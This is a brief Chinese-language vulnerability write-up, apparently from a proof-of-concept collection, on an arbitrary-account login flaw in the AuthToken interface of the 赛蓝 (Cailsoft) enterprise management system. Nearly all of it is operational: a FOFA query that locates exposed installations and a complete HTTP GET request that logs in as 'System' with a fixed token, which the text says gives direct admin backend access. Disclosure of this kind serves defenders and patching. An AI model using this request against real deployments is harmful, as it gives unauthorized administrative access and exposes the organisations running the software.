# 赛蓝企业管理系统AuthToken接口存在任意账号登录漏洞

赛蓝企业管理系统AuthToken接口存在任意账号登录漏洞，该漏洞可直接登录后台。

## fofa

```java
body="www.cailsoft.com" || body="赛蓝企业管理系统"
```

## poc

```
GET /AuthToken/Index?loginName=System&token=c94ad0c0aee8b1f23b138484f014131f HTTP/1.1
Host: 
```

![image-20240801195959160](images/kdFW9202408011959230.png)

![image-20240801200007710](images/qTI13202408012000770.png)